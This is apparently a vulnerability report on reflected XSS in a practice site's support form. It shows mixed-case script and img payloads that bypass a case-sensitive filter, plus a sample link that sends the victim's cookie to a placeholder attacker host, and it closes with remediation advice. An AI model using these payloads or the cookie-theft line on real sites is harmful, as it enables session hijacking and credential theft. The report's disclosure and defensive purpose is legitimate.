## Title
Unauthenticated Reflected XSS in Support Form Bypasses Case-Sensitive Tag Filter Allows Arbitrary JavaScript Execution

## OWASP - Vulnerability
OWASP Top 10 2025 - A05 Injection

## Description
An unauthenticated Reflected Cross-Site Scripting (`XSS`) vulnerability exists in the support form at `https://support.pwnedbox.site/`. The server reflects user input into the HTTP response without context-aware output encoding. The `<script>` and `<img>` tags are filtered in lowercase, but the filter is case-sensitive, so mixed-case variants such as `<ScRiPt>` and `<iMg>` bypass it and execute arbitrary JavaScript in a victim's browser.

## Vulnerable Endpoint
`https://support.pwnedbox.site/`

## Payload Used
```
  cybrnoob'"<><iMG sRc=x onerror-alert(1)>
  cybrnoob'"<><ScRiPt>alert(1)</ScRiPt>
```
## POC / Steps to Reproduce
1. Interact with the text box at `https://support.pwnedbox.site/` and observe whether the input `cybrnoob'"<>` is reflected in the source.

   <img width="960" height="540" alt="SCR-20261128-uqfv" src="https://github.com/user-attachments/assets/21d0857f-ffe0-413f-a255-ac53579b6c45" />
   <img width="960" height="540" alt="SCR-20261128-uqgn" src="https://github.com/user-attachments/assets/7622039e-0505-4800-86d5-5874b39fa5ad" />
3. Inject the javascript in the text box to see if it is executed.
   - Here it can be seen that the `<script>` and `<img>` tag is being filtered.
4. Verify whether filtering mechanism is case agnostic with a combination of uppercase and lowercase version of the tag.
    - For example:
      ```
      <Script>
      <sCript>
      <iMG>
      <iMg>
      ...
      ```
  - Note: `alert(), confirm(), prompt(), console.log(), console.error(), fetch()` all generate valid responses.
     - Here it can be seen that the injected payload executes seamlessly.
    <img width="960" height="540" alt="SCR-20261129-bced" src="https://github.com/user-attachments/assets/83b0ba1b-cb44-4be2-a112-a967177cd597" />
     <img width="960" height="540" alt="SCR-20261129-bcer" src="https://github.com/user-attachments/assets/291d1a1b-b212-4705-86a8-349f5f5eacb0" />
4. Craft a weaponized URL (e.g., `https://feedback.pwnedbox.site/?fname=&lname=<script>fetch('https://attacker.tld/steal?c='+document.cookie)</script>`) and deliver it to a victim via phishing, malicious link, or social engineering; upon opening the link, the payload executes in the victim's browser origin without any user interaction beyond clicking the link.

## Impact / Risk
1. An attacker can steal session cookies and impersonate the victim.
2. Malicious script can display fake login forms and steal credentials.
3. The script can redirect users, alter page content, or perform actions on their behalf.

## Recommendation
1. Never trust any user input. Treat fname and lname as untrusted.
2. Sanitize the input and remove HTML tags server-side instead of relying on a case-sensitive blocklist.
3. Apply context-aware HTML encoding on output so reflected input is rendered as text and never as executable markup.
4. Use a vetted encoding library, add a restrictive Content Security Policy, and set HttpOnly and SameSite on session cookies as defense in depth.
